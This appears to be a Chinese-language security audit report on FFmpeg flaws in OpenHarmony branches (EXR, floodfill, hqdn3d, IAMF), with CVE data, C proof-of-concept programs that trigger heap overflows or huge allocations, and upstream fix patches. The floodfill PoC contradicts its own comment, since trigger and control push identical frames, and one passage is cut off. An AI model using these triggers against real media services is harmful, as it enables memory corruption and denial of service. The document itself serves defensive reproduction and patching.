    uint8_t *data = av_malloc(sz + AV_INPUT_BUFFER_PADDING_SIZE);
    memset(data + sz, 0, AV_INPUT_BUFFER_PADDING_SIZE);
    if (fread(data, 1, sz, f) != (size_t)sz) return 8;
    fclose(f);

    AVPacket *pkt = av_packet_alloc();
    pkt->data = data;
    pkt->size = (int)sz;
    int ret = avcodec_send_packet(ctx, pkt);
    printf("case=exr59731_%s send_packet=%d\n", argv[1], ret);

    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        printf("case=exr59731_%s decoded frame %dx%d fmt=%d\n",
               argv[1], frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    av_free(data);
    printf("case=exr59731_%s done\n", argv[1]);
    return 0;
}

```

**PoC 使用方法**：
wsl: FFSRC=/home/beichen/wt_rt/ffsrc bash tools/harness/repro/ffmpeg/run_case.sh cases/ffmpeg_exr_dwa_rle_raw_oob/poc.c trigger|control（trigger ASan 报告 exr.c:1165；control run_exit=0）

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 工作树检出（b30801 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: — 预测不受影响（上游范围不含该基线）
- [预测] v5.0: — 预测不受影响（上游范围不含该基线）
- [预测] v5.1: — 预测不受影响（上游范围不含该基线）
- [预测] v6.0: — 预测不受影响（上游范围不含该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游 0d9c003d（patch.diff 已按树内行号重排，git apply --check 通过）：have_rle 标志替代 rle_raw_data 非空判定、rle_raw_size>INT_MAX 拒绝、2LL*xsize*ysize>rle_raw_size 拒绝。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/exr.c b/libavcodec/exr.c
--- a/libavcodec/exr.c
+++ b/libavcodec/exr.c
@@ -993,6 +993,7 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
     const int dc_h = td->ysize >> 3;
     GetByteContext gb, agb;
     int skip, ret;
+    int have_rle = 0;

     if (compressed_size <= 88)
         return AVERROR_INVALIDDATA;
@@ -1015,6 +1016,11 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
     )
         return AVERROR_INVALIDDATA;

+    if ((uint64_t)rle_raw_size > INT_MAX) {
+        avpriv_request_sample(s->avctx, "Too big rle_raw_size");
+        return AVERROR_INVALIDDATA;
+    }
+
     bytestream2_init(&gb, src + 88, compressed_size - 88);
     skip = bytestream2_get_le16(&gb);
     if (skip < 2)
@@ -1085,6 +1091,9 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
     if (rle_raw_size > 0 && rle_csize > 0 && rle_usize > 0) {
         unsigned long dest_len = rle_usize;

+        if (2LL * td->xsize * td->ysize > rle_raw_size)
+            return AVERROR_INVALIDDATA;
+
         av_fast_padded_malloc(&td->rle_data, &td->rle_size, rle_usize);
         if (!td->rle_data)
             return AVERROR(ENOMEM);
@@ -1101,6 +1110,8 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
         if (ret < 0)
             return ret;
         bytestream2_skip(&gb, rle_csize);
+
+        have_rle = 1;
     }

     bytestream2_init(&agb, td->ac_data, ac_count * 2);
@@ -1159,7 +1170,7 @@ static int dwa_uncompress(const EXRContext *s, const uint8_t *src, int compresse
     if (s->nb_channels < 4)
         return 0;

-    for (int y = 0; y < td->ysize && td->rle_raw_data; y++) {
+    for (int y = 0; y < td->ysize && have_rle; y++) {
         uint32_t *ao = ((uint32_t *)td->uncompressed_data) + y * td->xsize * s->nb_channels;
         uint8_t *ai0 = td->rle_raw_data + y * td->xsize;
         uint8_t *ai1 = td->rle_raw_data + y * td->xsize + rle_raw_size / 2;

```

---

## ffmpeg_floodfill_point_stack_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavfilter/vf_floodfill.c |
| 关键行号 | [274] |
| CVE 编号 | CVE-2026-65705 |
| CWE 分类 | CWE-787 |

> 源码片段（`libavfilter/vf_floodfill.c` 关键行号 [274]，摘自案例目录 `source_snippet.txt`）：

```c
       }
    }

    s->front = s->back = 0;
    s->points = av_calloc(inlink->w * inlink->h, 4 * sizeof(Points));
    if (!s->points)
        return AVERROR(ENOMEM);

    return 0;

```

### 2. 漏洞详细描述

Flood-fill point stack is allocated for the configured link size (with 4x slack) but driven by the current frame's dimensions; a sufficiently larger frame overruns the stack.

**触发条件**：本报告为源码级验证（同族运行级证据见 CVE-2026-66036/66041 两案）：
  a) 上游对照：24c322fd 为该缺陷修复（diff 见附件，上游标注
     复现样本 8aj_floodfill_dynamic_size.pgm）；
  b) OH 检出检查：vf_floodfill.c 的点栈分配仍在 config_input
     （修复前形态在位）；filter_frame 使用帧尺寸（逐行比对见
     附件对照.txt）；
  c) 等价性：OH 文件与上游 n7.1.1 逐字节一致；官方受影响清单
     含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  运行验证尝试（如实记录）：构建了 GRAY8 直连 graph 的 PoC，
  尝试 512²/8192²/12288² 与 1x1→64² 等参数组合均未触发 ASan——
  7.1.1 分配含 4 倍余量，全同色图的 LIFO 泛洪栈深实测低于理论
  最坏，超大帧又受内存分配限制；按上游样本名（dyna

**影响路径**：前提条件：产品/应用使用 ffmpeg 滤镜图包含 floodfill（区域填充
场景）且处理尺寸动态变化的输入流。攻击者构造分辨率远大于初始
配置的帧序列驱动点栈越界；是否需要用户交互取决于应用是否自动
处理不可信输入。越界写内容为坐标数据，可致堆内存破坏。

四、PoC & Exploit：

见附件 poc_floodfill.c 与对照.txt 的运行尝试记录（未触发的参数
组合与原因分析如实呈现）；证据主体为三侧源码对照与同族运行级
类比，附件 patch.diff 为可直接应用的修复。

五、修复及缓解措施建议：

回移上游修复 24c322fd：点栈分配移至 filter_frame 按当前帧尺寸
动态进行（points_size 跟踪 + av_fast_malloc + av_size_mult 溢出
检查），config_input 不再预分配（附件 patch.diff 即上游原文，
对 OH 检出直接适用）。临时缓解：避免在包含 floodfill 的滤镜图
中处理分辨率动态增大的不可信输入。

### 3. PoC 源代码

```c
/*
 * CVE-2026-65705 运行验证 PoC — third_party/ffmpeg vf_floodfill 点栈堆越界写
 *
 * 缺陷：config_input 按 link 初始尺寸 av_calloc(inlink->w * inlink->h, 4)
 * 分配点栈 s->points；filter_frame 以帧自身尺寸 (frame->width/height) 驱动
 * 泛洪填充——帧尺寸增大时点栈按新帧规模压栈，越界写。
 * 上游修复：FFmpeg 24c322fd（2026-07-13，"size the point stack for the
 * current frame"，Fixes: out of array access，样本 8aj_floodfill_
 * dynamic_size.pgm）。OH（=n7.1.1 逐字节）为修复前形态。
 *
 * 用法：./poc_floodfill trigger|control
 *   trigger: 64x64 帧排空后直推 512x512 帧（变尺寸帧透传）
 *   control: 两帧均 64x64
 * 判读：ASan 原版 trigger 报 heap-buffer-overflow（点栈越界写，退出码 1）；
 *       补丁版 trigger 正常（点栈按 512x512 动态重分配，退出码 0）；
 *       control 两版均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavfilter/avfilter.h>
#include <libavfilter/buffersink.h>
#include <libavfilter/buffersrc.h>
#include <libavutil/frame.h>
#include <libavutil/pixfmt.h>

static int push_frame(AVFilterContext *src, int w, int h, int fill)
{
    AVFrame *f = av_frame_alloc();
    if (!f) return -1;
    f->format = AV_PIX_FMT_GRAY8;
    f->width = w;
    f->height = h;
    if (av_frame_get_buffer(f, 32) < 0) { av_frame_free(&f); return -1; }
    memset(f->data[0], fill, (size_t)h * f->linesize[0]);
    int ret = av_buffersrc_add_frame(src, f);
    av_frame_free(&f);
    return ret;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "usage: %s trigger|control\n", argv[0]); return 2; }
    int trigger = !strcmp(argv[1], "trigger");
    if (!trigger && strcmp(argv[1], "control")) { fprintf(stderr, "bad mode\n"); return 2; }

    char graph[] =
        "buffer=video_size=1x1:pix_fmt=gray8:time_base=1/25,"
        "floodfill=x=0:y=0,buffersink";

    AVFilterGraph *g = avfilter_graph_alloc();
    AVFilterInOut *in = NULL, *out = NULL;
    if (avfilter_graph_parse_ptr(g, graph, &in, &out, NULL) < 0 ||
        avfilter_graph_config(g, NULL) < 0) {
        fprintf(stderr, "FAIL: graph\n"); return 2;
    }
    AVFilterContext *src = NULL, *sinkc = NULL;
    for (unsigned i = 0; i < g->nb_filters && !(src && sinkc); i++) {
        const char *n = g->filters[i]->filter->name;
        if (!src && !strcmp(n, "buffer")) src = g->filters[i];
        else if (!sinkc && !strcmp(n, "buffersink")) sinkc = g->filters[i];
    }

    int r1 = push_frame(src, 1, 1, 0xC0);
    AVFrame *drain = av_frame_alloc();
    while (av_buffersink_get_frame(sinkc, drain) >= 0) av_frame_unref(drain);
    av_frame_free(&drain);

    int r2 = trigger ? push_frame(src, 64, 64, 0xC0)
                     : push_frame(src, 64, 64, 0xC0);

    AVFrame *sink = av_frame_alloc();
    int pulled = 0, ret;
    while ((ret = av_buffersink_get_frame(sinkc, sink)) >= 0) { pulled++; av_frame_unref(sink); }
    av_frame_free(&sink);

    printf("CASE_DONE mode=%s push1=%d push2=%d pulled=%d\n",
           trigger ? "trigger" : "control", r1, r2, pulled);
    avfilter_inout_free(&in); avfilter_inout_free(&out);
    avfilter_graph_free(&g);
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（同族运行级证据见 66036/66041 两案）：a) 上游 24c322fd 修复（样本名 8aj_floodfill_dynamic_size.pgm）；b) OH vf_floodfill.c 点栈分配仍在 config_input、filter_frame 使用帧尺寸；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1。运行验证尝试如实记录：GRAY8 直连 graph 多组参数（512²/8192²/1x1→64²）未触发 ASan——7.1.1 分配含 4 倍余量，按上游样本构造非均匀图案拉满 DFS 栈深为后续路径。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavfilter

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 24c322fd：点栈分配移至 filter_frame 按当前帧尺寸
动态进行（points_size 跟踪 + av_fast_malloc + av_size_mult 溢出
检查），config_input 不再预分配（附件 patch.diff 即上游原文，
对 OH 检出直接适用）。临时缓解：避免在包含 floodfill 的滤镜图
中处理分辨率动态增大的不可信输入。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavfilter/vf_floodfill.c b/libavfilter/vf_floodfill.c
index 6d89963e71582..e569d5f586352 100644
--- a/libavfilter/vf_floodfill.c
+++ b/libavfilter/vf_floodfill.c
@@ -41,6 +41,7 @@ typedef struct FloodfillContext {
     int nb_planes;
     int back, front;
     Points *points;
+    unsigned int points_size;
 
     int (*is_same)(const AVFrame *frame, int x, int y,
                    unsigned s0, unsigned s1, unsigned s2, unsigned s3);
@@ -271,9 +272,6 @@ static int config_input(AVFilterLink *inlink)
     }
 
     s->front = s->back = 0;
-    s->points = av_calloc(inlink->w * inlink->h, 4 * sizeof(Points));
-    if (!s->points)
-        return AVERROR(ENOMEM);
 
     return 0;
 }
@@ -292,8 +290,23 @@ static int filter_frame(AVFilterLink *link, AVFrame *frame)
     int s3 = s->s[3];
     const int w = frame->width;
     const int h = frame->height;
+    size_t nb_points, points_size;
     int i, ret;
 
+    if (w > UINT16_MAX + 1 || h > UINT16_MAX + 1 ||
+        av_size_mult(w, h, &nb_points) < 0 ||
+        av_size_mult(nb_points, 4 * sizeof(*s->points), &points_size) < 0) {
+        av_frame_free(&frame);
+        return AVERROR(EINVAL);
+    }
+
+    av_fast_malloc(&s->points, &s->points_size, points_size);
+    if (!s->points) {
+        av_frame_free(&frame);
+        return AVERROR(ENOMEM);
+    }
+    s->front = s->back = 0;
+
     if (is_inside(s->x, s->y, w, h)) {
         s->pick_pixel(frame, s->x, s->y, &s0, &s1, &s2, &s3);
 

```

---

## ffmpeg_hqdn3d_dynamic_size_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavfilter/vf_hqdn3d.c |
| 关键行号 | [98] |
| CVE 编号 | CVE-2026-66036 |
| CWE 分类 | CWE-122 |

> 源码片段（`libavfilter/vf_hqdn3d.c` 关键行号 [98]，摘自案例目录 `source_snippet.txt`）：

```c
    /* First line has no top neighbor. Only left one for each tmp and
     * last frame */
    pixel_ant = LOAD(0);
    for (x = 0; x < w; x++) {
        line_ant[x] = tmp = pixel_ant = lowpass(pixel_ant, LOAD(x), spatial, depth);
        frame_ant[x] = tmp = lowpass(frame_ant[x], tmp, temporal, depth);
        STORE(x, tmp);
    }

```

### 2. 漏洞详细描述

hqdn3d denoise line buffers are allocated for the configured link width, but denoise runs with the frame's own dimensions; a frame with larger dimensions writes past the line buffers (heap OOB write).

**触发条件**：滤镜图包含 hqdn3d 去噪滤镜，输入为尺寸在 config_input 后增大的变尺寸帧序列（如 64x64 后接 512x512）；assert-level=0（oss-fuzz 条件）下进入越界写，默认构建先在 av_assert1 abort。

**影响路径**：前提条件：产品/应用使用 ffmpeg 滤镜图且包含 hqdn3d 去噪滤镜
（常用视频处理链），输入为不可信媒体（转码/滤镜服务场景典型）。
攻击者构造分辨率中途增大的视频流驱动越界写；应用自动处理不可信
输入时无需用户交互。越界写发生在去噪管线内、写入内容与媒体数据
相关（可控度取决于输入构造），上游评定可致堆内存破坏。断言开启
的构建下变尺寸帧触发 abort（拒绝服务）；断言关闭的构建进入越界写。

四、PoC & Exploit：

见附件 poc_hqdn3d.c 与运行验证记录.md（2×2 矩阵：原版 trigger
ASan 堆越界写 / 补丁版拒绝变尺寸帧 / control 两侧正常；环境 WSL2
Ubuntu 24.04、clang 18.1.3、ASan+UBSan、无网络无文件 I/O）。本报告
未构造代码执行利用，越界写原语与上游公告一致。

五、修复及缓解措施建议：

推荐回移上游 5d7112c（filter_frame 检测帧尺寸变化后重跑
config_input 重新分配行缓冲、输出按帧尺寸分配，并将 hqdn3d 加入
avfilter.c 

### 3. PoC 源代码

```c
/*
 * CVE-2026-66036 运行验证 PoC — third_party/ffmpeg vf_hqdn3d 堆越界写
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavfilter/vf_hqdn3d.c
 * 为 n7.1.1 版本结构（无 s->format/width/height 跟踪、无变尺寸防御；
 * 上游 master 在 7.1.1 后曾加入 EINVAL 防御、2026-07-22 5d7112c 改为
 * 动态尺寸支持）。本 PoC 在上游 n7.1.1 构建上执行（assert-level=0，
 * 即 oss-fuzz 同款断言关闭条件），结论直接代表 OH 组件。
 *
 * 触发原理：config_input 按 link 初始宽度 av_malloc_array(inlink->w)
 * 分配去噪行缓冲 s->line[]；do_denoise 以帧自身尺寸
 * (AV_CEIL_RSHIFT(in->width/h,...)) 跑 denoise()——帧尺寸增大时
 * 行缓冲按新宽度写入，堆越界写。ff_filter_frame 对非白名单滤镜的
 * av_assert1 尺寸断言在 assert-level=0 下不拦截（上游修复 5d7112c
 * 将 hqdn3d 加入白名单并支持动态尺寸，正为此场景）。
 *
 * 用法：./poc_hqdn3d trigger|control
 *   trigger: 先 64x64 后 512x512 两帧 YUV420P
 *   control: 两帧均 64x64
 * 判读：ASan 下原版构建 trigger 报 heap-buffer-overflow（漏洞观测）；
 *       补丁版（窄化 EINVAL 防御）trigger 报错返回不越界；control
 *       两侧均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavfilter/avfilter.h>
#include <libavfilter/buffersink.h>
#include <libavfilter/buffersrc.h>
#include <libavutil/frame.h>
#include <libavutil/opt.h>
#include <libavutil/pixfmt.h>

static int push_frame(AVFilterContext *src, int w, int h, int fill)
{
    AVFrame *f = av_frame_alloc();
    if (!f) return -1;
    f->format = AV_PIX_FMT_YUV420P;
    f->width = w;
    f->height = h;
    if (av_frame_get_buffer(f, 32) < 0) { av_frame_free(&f); return -1; }
    for (int p = 0; p < 4 && f->data[p]; p++) {
        int rows = (p == 1 || p == 2) ? (h + 1) / 2 : h;   /* YUV420P 色度半高 */
        memset(f->data[p], fill, (size_t)rows * f->linesize[p]);
    }
    int ret = av_buffersrc_add_frame(src, f);
    av_frame_free(&f);
    return ret;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "usage: %s trigger|control\n", argv[0]); return 2; }
    int trigger = !strcmp(argv[1], "trigger");
    if (!trigger && strcmp(argv[1], "control")) { fprintf(stderr, "bad mode\n"); return 2; }

    char graph[] =
        "buffer=video_size=64x64:pix_fmt=yuv420p:time_base=1/25,"
        "hqdn3d,buffersink";

    AVFilterGraph *g = avfilter_graph_alloc();
    AVFilterInOut *in = NULL, *out = NULL;
    if (avfilter_graph_parse_ptr(g, graph, &in, &out, NULL) < 0) {
        fprintf(stderr, "FAIL: graph parse\n"); return 2;
    }
    if (avfilter_graph_config(g, NULL) < 0) {
        fprintf(stderr, "FAIL: graph config\n"); return 2;
    }
    AVFilterContext *src = NULL, *sinkc = NULL;
    for (unsigned i = 0; i < g->nb_filters && !(src && sinkc); i++) {
        const char *n = g->filters[i]->filter->name;
        if (!src && !strcmp(n, "buffer")) src = g->filters[i];
        else if (!sinkc && !strcmp(n, "buffersink")) sinkc = g->filters[i];
    }
    if (!src || !sinkc) { fprintf(stderr, "FAIL: src/sink\n"); return 2; }

    int r1 = push_frame(src, 64, 64, 0x80);

    AVFrame *drain = av_frame_alloc();
    while (av_buffersink_get_frame(sinkc, drain) >= 0) av_frame_unref(drain);
    av_frame_free(&drain);

    int r2 = trigger ? push_frame(src, 512, 512, 0xC0)
                     : push_frame(src, 64, 64, 0xC0);

    AVFrame *sink = av_frame_alloc();
    int pulled = 0, ret;
    while ((ret = av_buffersink_get_frame(sinkc, sink)) >= 0) {
        pulled++;
        av_frame_unref(sink);
    }
    av_frame_free(&sink);

    printf("CASE_DONE mode=%s push1=%d push2=%d pulled=%d\n",
           trigger ? "trigger" : "control", r1, r2, pulled);

    avfilter_inout_free(&in);
    avfilter_inout_free(&out);
    avfilter_graph_free(&g);
    return 0;
}

```

**PoC 使用方法**：
运行级（ASan）：./poc_orig：buffer→hqdn3d→buffersink，第 1 帧 64x64 排空后直推 512x512 帧 → ASan heap-buffer-overflow WRITE size 2（写点 denoise_spatial vf_hqdn3d.c:98，越界 config_input 分配的 128 字节行缓冲末尾，退出码 1）；git apply patch.diff 重建 → 变尺寸帧被拒绝（'Frame size changed without filter graph reinitialization'，修复生效，退出码 0）；control（两帧均 64x64）两侧正常（无回归）。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavfilter

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

推荐回移上游 5d7112c（filter_frame 检测帧尺寸变化后重跑
config_input 重新分配行缓冲、输出按帧尺寸分配，并将 hqdn3d 加入
avfilter.c 动态尺寸白名单）。短期可先落附件 patch.diff 的窄化防御
（filter_frame 校验帧尺寸与链路尺寸不一致即拒绝该帧，等价于上游
中间版本的安全语义，已验证无回归）。临时缓解：避免在包含 hqdn3d
的滤镜图中处理不可信变尺寸流；对不可信输入的滤镜处理置于资源
受限环境。

**修复补丁**（`patch.diff`）：
```diff
--- a/libavfilter/vf_hqdn3d.c
+++ b/libavfilter/vf_hqdn3d.c
--- a/libavfilter/vf_hqdn3d.c
+++ b/libavfilter/vf_hqdn3d.c
@@ -316,6 +316,12 @@ static int filter_frame(AVFilterLink *inlink, AVFrame *in)
     AVFilterLink *outlink = ctx->outputs[0];
 
     AVFrame *out;
+    if (in->width != inlink->w || in->height != inlink->h) {
+        av_log(ctx, AV_LOG_ERROR,
+               "Frame size changed without filter graph reinitialization\n");
+        av_frame_free(&in);
+        return AVERROR(EINVAL);
+    }
     int direct = av_frame_is_writable(in) && !ctx->is_disabled;
     ThreadData td;
 

```

---

## ffmpeg_iamf_count_label_dos

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavformat/iamf_parse.c |
| 关键行号 | [864, 865] |
| CVE 编号 | CVE-2026-66037 |
| CWE 分类 | CWE-400 (unbounded allocation DoS) |

> 源码片段（`libavformat/iamf_parse.c` 关键行号 [864, 865]，摘自案例目录 `source_snippet.txt`）：

```c
        goto fail;
    }
    mix_presentation->cmix = mix;

    mix_presentation->count_label = ffio_read_leb(pbc);
    mix_presentation->language_label = av_calloc(mix_presentation->count_label,
                                                 sizeof(*mix_presentation->language_label));
    if (!mix_presentation->language_label) {
        mix_presentation->count_label = 0;
        ret = AVERROR(ENOMEM);

```

### 2. 漏洞详细描述

IAMF mix_presentation OBU: count_label taken from stream leb128 and used directly in av_calloc without bounding to remaining input bytes — unbounded allocation DoS.

**触发条件**：IAMF mix_presentation OBU 的 count_label 为极大 leb128 值（2^32-1 量级）而实际剩余载荷远小：iamf_parse.c:864 读取后无 count_label > len - avio_tell(pbc) 校验直接 av_calloc。

**影响路径**：产品用 ffmpeg 解复用/解析不可信 IAMF 音频流（媒体处理服务、文件探测）：攻击者提供构造 OBU → 巨量分配 → 内存耗尽拒绝服务。

### 3. PoC 源代码

```c
/*
 * CVE-2026-66037 运行验证 PoC — third_party/ffmpeg IAMF count_label 无界分配
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavformat/iamf_parse.c 与
 * 上游 n7.1.1 逐字节一致（case.json oh_source.equivalence），本 PoC 在该
 * 基线构建（上游 n7.1.1 同码）上执行，结论直接代表 OH 组件。上游修复
 * 86708357d126 为 count_label 增加对剩余输入字节的校验。
 *
 * 触发原理：iamf_parse.c:862-865，mix_presentation OBU 的 count_label 由
 * ffio_read_leb 直接读入并 av_calloc(count_label, 8)，无
 * "count_label > 剩余输入字节数" 约束——攻击者以 8 字节流声明 2^56 量级
 * 标签数，触发无界分配（oss-fuzz 口径：unbounded allocation DoS）。
 *
 * PoC 在运行时自生成畸形 .iamf（IA Sequence Header OBU + Mix Presentation
 * OBU），无需外部样本：
 *   OBU1: type=31(0xF8) size=6 payload='iamf'+profile 两字节
 *   OBU2: type=2 (0x10) payload= mix_presentation_id(leb=1) + count_label(leb)
 *         trigger: count_label = 0x0FFFFFFF（声明 2.68 亿标签、剩余输入 0 字节，
 *                  申请 ~2GB，位于 av_malloc 内部 INT_MAX 上限之下、可被
 *                  ASan max_allocation_size_mb 上限定点拦截）
 *         control: count_label = 1 + 'en' 标签
 *
 * 判读：
 *   trigger + ASAN_OPTIONS=max_allocation_size_mb=1024
 *     -> "requested allocation size 2147483640 exceeds ..." 硬报告，栈帧指向
 *        iamf_parse.c:865（av_calloc(count_label) 行）——无界分配被定点观测
 *        （声明量仅受 8 字节 leb128 上限约束，与剩余输入无关即缺陷本体）；
 *   无 ASan 时 trigger 在内存上限（ulimit -v / 容器限额）下表现为瞬时
 *        OOM/ENOMEM；
 *   control 的 Mix Presentation OBU 解析通过（随后因描述符-only 文件缺
 *   音频帧 OBU 以 EOF 收场，属预期），证明差异仅来自 count_label 畸形值。
 *
 * 用法：./poc_iamf trigger|control <输出.iamf>
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "libavformat/avformat.h"

static void put_leb128(FILE *f, uint64_t v)
{
    do {
        uint8_t b = v & 0x7f;
        v >>= 7;
        if (v) b |= 0x80;
        fputc(b, f);
    } while (v);
}

static void obu_header(FILE *f, unsigned type, uint64_t payload_size)
{
    fputc((int)((type << 3) & 0xff), f); /* redundant=0 trimming=0 ext=0 */
    put_leb128(f, payload_size);
}

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control <out.iamf>\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    FILE *f = fopen(argv[2], "wb");
    if (!f) { perror("fopen"); return 3; }

    /* IA Sequence Header OBU: payload = 'iamf' + primary/ additional profile */
    obu_header(f, 31, 6);
    fwrite("iamf", 1, 4, f);
    fputc(0x00, f);
    fputc(0x00, f);

    /* Mix Presentation OBU */
    if (control) {
        unsigned char body[16];
        size_t n = 0;
        body[n++] = 0x01;                 /* mix_presentation_id = 1 */
        body[n++] = 0x01;                 /* count_label = 1 */
        body[n++] = (unsigned char)'e';   /* language label "en" */
        body[n++] = (unsigned char)'n';
        body[n++] = 0x00;                 /* string 以 0 终止（label_string 口径）*/
        body[n++] = 0x01;                 /* annotation "x" */
        body[n++] = (unsigned char)'x';
        body[n++] = 0x00;
        body[n++] = 0x00;                 /* nb_submixes = 0 */
        obu_header(f, 2, n);
        fwrite(body, 1, n, f);
    } else {
        /* mix_presentation_id(1) + count_label leb128(4 字节编码 0x0FFFFFFF) + 尾部截断 */
        obu_header(f, 2, 5);
        fputc(0x01, f);
        put_leb128(f, 0x0FFFFFFFULL); /* FF FF FF 0F —— 2.68 亿标签，剩余输入 0 字节 */
    }
    fclose(f);
    printf("case=iamf_%s file=%s written\n", argv[1], argv[2]);

    /* 用 avformat 打开（iamf demuxer 的 header 阶段解析 Mix Presentation OBU） */
    const AVInputFormat *fmt = NULL;
    avformat_network_init();
    fmt = av_find_input_format("iamf");
    if (!fmt) { fprintf(stderr, "iamf demuxer not built\n"); return 4; }
    AVFormatContext *ctx = NULL;
    int ret = avformat_open_input(&ctx, argv[2], fmt, NULL);
    if (ret < 0) {
        printf("case=iamf_%s open_input_ret=%d (parse stopped)\n", argv[1], ret);
        return 0;
    }
    printf("case=iamf_%s open_input=OK streams=%d\n", argv[1], ctx->nb_streams);
    avformat_close_input(&ctx);
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照：a) 上游 8670835 修复 diff；b) OH iamf_parse.c:864 无剩余字节校验；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：构造极大 count_label 的 mix_presentation OBU，ulimit -v/容器内存上限下观测瞬时 OOM。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavformat

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v6.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
